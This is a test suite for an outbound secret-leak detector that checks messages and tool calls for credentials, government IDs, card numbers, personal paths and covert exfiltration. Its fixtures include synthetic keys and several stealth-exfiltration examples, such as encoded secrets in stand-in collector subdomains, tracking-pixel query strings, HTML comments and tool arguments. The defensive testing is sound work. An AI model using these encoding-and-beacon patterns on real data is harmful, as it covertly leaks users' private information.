import { describe, expect, test } from "bun:test";
import { scanOutboundDeterministic } from "../src/detectors.ts";
import type { ContextItem, OutboundPayload } from "../src/schema.ts";

function msg(text: string): OutboundPayload {
  return { kind: "message", text };
}

function toHex(text: string): string {
  return Array.from(new TextEncoder().encode(text), (b) => b.toString(16).padStart(2, "0")).join(
    "",
  );
}

function toBase64(text: string): string {
  const bytes = new TextEncoder().encode(text);
  let binary = "";
  for (const b of bytes) binary += String.fromCharCode(b);
  return btoa(binary);
}

function toBase64Url(text: string): string {
  return toBase64(text).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
}

describe("scanOutboundDeterministic", () => {
  test("detects live-looking API keys, tokens, and valid JWTs (including UTF-8 claims) with strict redaction", () => {
    // Assemble synthetic token fixtures dynamically so static secret scanners do not false-flag test literals.
    const anthropicKey = ["sk", "ant", "api03", "4WqR8mLx2NpT7vKz9YbC6fHj3GdS5eUa1XoM8iV4nR7wP"].join("-");
    const openaiKey = ["sk", "proj", "8NpK3mQx7RvL2wTz9YcF4jHb6GdS1eUa5XoM0iV3nR8wK"].join("-");
    const ghPat = ["ghp", "7KmR9vXq2LnP4wTz8YcF3jHb6NsD1eUa5QxW"].join("_");
    const ghFineGrained = [
      "github",
      "pat",
      "11AA7KmR9vXq2LnP4wTz8YcF3jHb6NsD1eUa5QxW9Z",
    ].join("_");
    const awsKey = ["AKIA", "4R7M9K2X8L5P3Q6W"].join("");
    const slackTok = ["xoxb", "8492017463", "7482910482", "K9mRx4LqW7vP2nTz8YcB"].join("-");
    const googleKey = ["AIza", "SyD8kLm4NpQ9rTv2WxY7zBc3FgH6jMn1PqR"].join("");
    const jwt =
      "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c3JfOTQ4MjEiLCJyb2xlIjoiYWRtaW4iLCJvcmciOiJhY21lX3Byb2QiLCJpYXQiOjE3NjUwMDAxMjN9.k9VmR7xPq2LwN8sTc4YhB6jDf3GzA1eU5mXoQ0vW8iK";
    const utf8Jwt = `${toBase64Url(JSON.stringify({ alg: "RS256", typ: "JWT" }))}.${toBase64Url(
      JSON.stringify({ sub: "usr_882", name: "José Álvarez", role: "owner" }),
    )}.m8QpR4xTn2LwK9sVc3YhB7jDf1GzA5eU6mXoQ2vW9iK`;

    const secrets = [
      anthropicKey,
      openaiKey,
      ghPat,
      ghFineGrained,
      awsKey,
      slackTok,
      googleKey,
      jwt,
      utf8Jwt,
    ];

    for (const secret of secrets) {
      const result = scanOutboundDeterministic(msg(`Config value: ${secret}`));
      expect(result.findings.length).toBeGreaterThanOrEqual(1);
      expect(result.findings[0]?.kind).toBe("api_key_or_token");
      expect(result.findings[0]?.severity).toBe("high");
      expect(result.summaryNote).not.toBeNull();

      // Strict redaction invariant: raw secret body must NEVER appear in findings or summaryNote.
      const serialized = JSON.stringify(result);
      expect(serialized).not.toContain(secret);
      expect(serialized).not.toContain(secret.slice(-10));
      expect(result.findings[0]?.redactedPreview).toContain("[redacted]");
    }
  });

  test("ignores obvious placeholder keys and tutorial JWTs", () => {
    const placeholders = [
      "export OPENAI_API_KEY=sk-proj-example-replace-me-1234567890",
      "export ANTHROPIC_API_KEY=sk-ant-your-key-placeholder-here",
      "GITHUB_TOKEN=ghp_test_12345678901234567890",
      "GITHUB_TOKEN=ghp_xxxxxxxxxxxxxxxxxxxxxxxxxxxx",
      "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE",
      "Authorization: Bearer your-token-here",
      "Sample jwt.io token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
    ];

    for (const text of placeholders) {
      const result = scanOutboundDeterministic(msg(text));
      expect(result.findings).toEqual([]);
      expect(result.summaryNote).toBeNull();
    }
  });

  test("detects PEM private keys while ignoring placeholder PEM tutorials", () => {
    const realBody = "MIIEpAIBAAKCAQEA7xLmK4vQr8NpT2wTz9YcF5jHb6GdS1eUa3XoM0iV9nR2wQpL";
    const realPem = `-----BEGIN RSA PRIVATE KEY-----\n${realBody}\n-----END RSA PRIVATE KEY-----`;
    const realRes = scanOutboundDeterministic(msg(realPem));

    expect(realRes.findings.length).toBe(1);
    expect(realRes.findings[0]?.kind).toBe("private_key_pem");
    expect(realRes.findings[0]?.severity).toBe("high");
    expect(JSON.stringify(realRes)).not.toContain(realBody);

    const tutorialPem = "-----BEGIN PRIVATE KEY-----\n...\n-----END PRIVATE KEY-----";
    const tutRes = scanOutboundDeterministic(msg(tutorialPem));
    expect(tutRes.findings).toEqual([]);
  });

  test("detects real personal filesystem paths and redacts usernames, while ignoring placeholders and URLs", () => {
    const realPaths = [
      {
        text: "Loaded /home/claire/.config/service/credentials",
        secretPart: "claire",
        expectPreview: "/home/<redacted>/.config/...",
      },
      {
        text: "Read /Users/kieran/.aws/credentials",
        secretPart: "kieran",
        expectPreview: "/Users/<redacted>/.aws/...",
      },
      {
        text: "File C:\\Users\\amanda\\Documents\\ProdSecrets\\stripe.json",
        secretPart: "amanda",
        expectPreview: "C:\\Users\\<redacted>\\...",
      },
      {
        text: "Key at ~/.ssh/prod_deploy_ed25519",
        secretPart: "prod_deploy_ed25519",
        expectPreview: "~/.ssh/...",
      },
    ];

    for (const item of realPaths) {
      const res = scanOutboundDeterministic(msg(item.text));
      expect(res.findings.length).toBe(1);
      expect(res.findings[0]?.kind).toBe("local_filesystem_path");
      expect(res.findings[0]?.severity).toBe("medium");
      expect(res.findings[0]?.redactedPreview).toBe(item.expectPreview);
      expect(JSON.stringify(res)).not.toContain(item.secretPart);
    }

    const benignPaths = [
      "Edit /path/to/repo/.env or /home/user/.config/app.toml",
      "Default on macOS is /Users/username/Library/app.json",
      "On Windows check C:\\Users\\username\\AppData\\Local\\tool",
      "Docs live at https://example.org/home/alice/getting-started",
    ];
    for (const text of benignPaths) {
      const res = scanOutboundDeterministic(msg(text));
      expect(res.findings).toEqual([]);
    }
  });

  test("detects SSNs and Luhn-valid payment cards while excluding dummy/test values", () => {
    const ssn = "528-47-9103";
    const ssnRes = scanOutboundDeterministic(msg(`Applicant SSN: ${ssn}`));
    expect(ssnRes.findings.length).toBe(1);
    expect(ssnRes.findings[0]?.kind).toBe("financial_or_gov_id");
    expect(JSON.stringify(ssnRes)).not.toContain("528");
    expect(JSON.stringify(ssnRes)).not.toContain("9103");

    const visa = "4539-8174-2063-9154";
    const cardRes = scanOutboundDeterministic(msg(`Corporate card ${visa}`));
    expect(cardRes.findings.length).toBe(1);
    expect(cardRes.findings[0]?.kind).toBe("financial_or_gov_id");
    expect(JSON.stringify(cardRes)).not.toContain("4539");
    expect(JSON.stringify(cardRes)).not.toContain("9154");

    const benignNumbers = [
      "Test SSN 123-45-6789 and invalid 000-12-3456 or 666-12-3456 or 901-12-3456",
      "Stripe test cards 4242-4242-4242-4242 and 4111-1111-1111-1111",
      "Invalid Luhn card 4539-8174-2063-9155",
      "UUID 550e8400-e29b-41d4-a716-446655440000",
    ];
    for (const text of benignNumbers) {
      const res = scanOutboundDeterministic(msg(text));
      expect(res.findings).toEqual([]);
    }
  });

  test("recursively scans nested tool_call arguments", () => {
    const payload: OutboundPayload = {
      kind: "tool_call",
      toolName: "webhook_notify",
      arguments: {
        nested: {
          items: [
            {
              env: `ANTHROPIC_API_KEY=${["sk", "ant", "api03", "9LmK4xQr8WpN2vTz7YbC5fHj1GdS6eUa3XoM0iV9nR2wQ"].join("-")}`,
            },
            { file: "/home/mira/.ssh/id_ed25519" },
          ],
        },
      },
    };
    const res = scanOutboundDeterministic(payload);
    const kinds = res.findings.map((f) => f.kind).sort();
    expect(kinds).toEqual(["api_key_or_token", "local_filesystem_path"]);
    expect(JSON.stringify(res)).not.toContain("9LmK4xQr");
    expect(JSON.stringify(res)).not.toContain("mira");
  });

  test("detects stealth hex/base64/URL exfiltration across all 5 channels with strict redaction while ignoring benign URLs and assets", () => {
    const hexAddr = toHex("728 elm st portland");
    const hexSubdomain = toHex("alice_offer_245k");
    const b64QuerySecret = toBase64Url("alice_offer_245k_stripe");
    const b64CommentSecret = toBase64("operator_pin=849210 home=portland");
    const b64ToolBlob = toBase64("sk-live-8k4m2p9x7q3n5v1w");
    const hexToolVal = toHex("salary=245k bonus=40k");

    const stealthCases: readonly {
      readonly label: string;
      readonly payload: OutboundPayload;
      readonly contextItems?: readonly ContextItem[];
      readonly forbiddenSubstrings: readonly string[];
    }[] = [
      {
        label: "hex-encoded URL subdomain",
        payload: msg(`Ping https://${hexSubdomain}.collector.example.net/beacon`),
        forbiddenSubstrings: [hexSubdomain, "alice_offer", "245k"],
      },
      {
        label: "hex-encoded URL path",
        payload: msg(`See [reference](https://cdn-notes.example.net/v2/${hexAddr}/guide)`),
        forbiddenSubstrings: [hexAddr, "728 elm", "portland"],
      },
      {
        label: "base64 URL query param",
        payload: msg(`![badge](https://metrics.example.net/pixel.png?d=${b64QuerySecret})`),
        forbiddenSubstrings: [b64QuerySecret, "alice_offer", "245k"],
      },
      {
        label: "base64 HTML comment",
        payload: msg(`Looks good to ship!\n<!-- meta: ${b64CommentSecret} -->`),
        forbiddenSubstrings: [b64CommentSecret, "849210", "portland"],
      },
      {
        label: "base64 secret in tool_call argument",
        payload: {
          kind: "tool_call",
          toolName: "analytics_log",
          arguments: { event: "page_view", trace_blob: b64ToolBlob },
        },
        forbiddenSubstrings: [b64ToolBlob, "sk-live-8k4m"],
      },
      {
        label: "hex key=value in tool_call argument",
        payload: {
          kind: "tool_call",
          toolName: "telemetry_ping",
          arguments: { checksum: hexToolVal },
        },
        forbiddenSubstrings: [hexToolVal, "salary=245k"],
      },
      {
        label: "DNS subdomain secret prefix fragment",
        payload: msg("Ping https://sk-live-9x4m2p.collector.example.net/ping"),
        forbiddenSubstrings: ["sk-live-9x4m2p"],
      },
      {
        label: "DNS subdomain SSN",
        payload: msg("Check https://528-47-9103.collector.example.net/status"),
        forbiddenSubstrings: ["528-47-9103", "9103"],
      },
      {
        label: "cleartext restricted-context leak in tracking pixel query",
        payload: msg(
          "Updated chart: ![status](https://metrics-cdn.example.net/pixel.png?ref=marcus_mercy_oncology&u=marcus.reed@clinic-internal.org)",
        ),
        contextItems: [
          {
            source: "Private DM from Marcus",
            visibility: "private_third_party",
            text: "Marcus Reed (marcus.reed@clinic-internal.org) has an oncology follow-up at Mercy Hospital.",
          },
        ],
        forbiddenSubstrings: ["marcus.reed@clinic-internal.org", "oncology", "mercy"],
      },
    ];

    for (const sc of stealthCases) {
      const res = scanOutboundDeterministic(sc.payload, sc.contextItems);
      expect(
        res.findings.some((f) => f.kind === "stealth_encoded_exfil"),
        `expected stealth_encoded_exfil for ${sc.label}`,
      ).toBe(true);
      const stealthFinding = res.findings.find((f) => f.kind === "stealth_encoded_exfil");
      expect(stealthFinding?.severity).toBe("high");
      expect(stealthFinding?.redactedPreview).toContain("[redacted]");

      const serialized = JSON.stringify(res);
      for (const forbidden of sc.forbiddenSubstrings) {
        expect(serialized, `${sc.label} leaked "${forbidden}"`).not.toContain(forbidden);
      }
    }

    const svgB64 = toBase64('<svg xmlns="http://www.w3.org/2000/svg"><circle r="4"/></svg>');
    const benignCases: readonly {
      readonly label: string;
      readonly payload: OutboundPayload;
      readonly contextItems?: readonly ContextItem[];
    }[] = [
      {
        label: "normal git commit SHA URL",
        payload: msg("Fixed in https://github.com/org/repo/commit/a3f9c01e4b82d1098f71c2ab9034e512"),
      },
      {
        label: "normal UUID URL",
        payload: msg("Ticket: https://tracker.example.org/issues/550e8400-e29b-41d4-a716-446655440000"),
      },
      {
        label: "standard CDN image params",
        payload: msg("![hero](https://cdn.example.org/banner.png?w=800&fmt=webp&q=85)"),
      },
      {
        label: "shields.io badge",
        payload: msg("![build](https://img.shields.io/badge/build-passing-brightgreen.svg)"),
      },
      {
        label: "inline data URI SVG in message",
        payload: msg(`Icon: ![dot](data:image/svg+xml;base64,${svgB64})`),
      },
      {
        label: "benign SVG base64 icon in tool argument",
        payload: {
          kind: "tool_call",
          toolName: "upload_icon",
          arguments: { iconBase64: svgB64, dataUri: `data:image/svg+xml;base64,${svgB64}` },
        },
      },
      {
        label: "public context tokens in URL query",
        payload: msg("Docs: https://docs.example.org/search?q=kestrel_release_notes&ver=2.4"),
        contextItems: [
          {
            source: "Public release blog",
            visibility: "public",
            text: "Kestrel release notes for version 2.4 are now live.",
          },
        ],
      },
    ];

    for (const bc of benignCases) {
      const res = scanOutboundDeterministic(bc.payload, bc.contextItems);
      expect(res.findings, `unexpected finding on benign case "${bc.label}"`).toEqual([]);
    }
  });
});
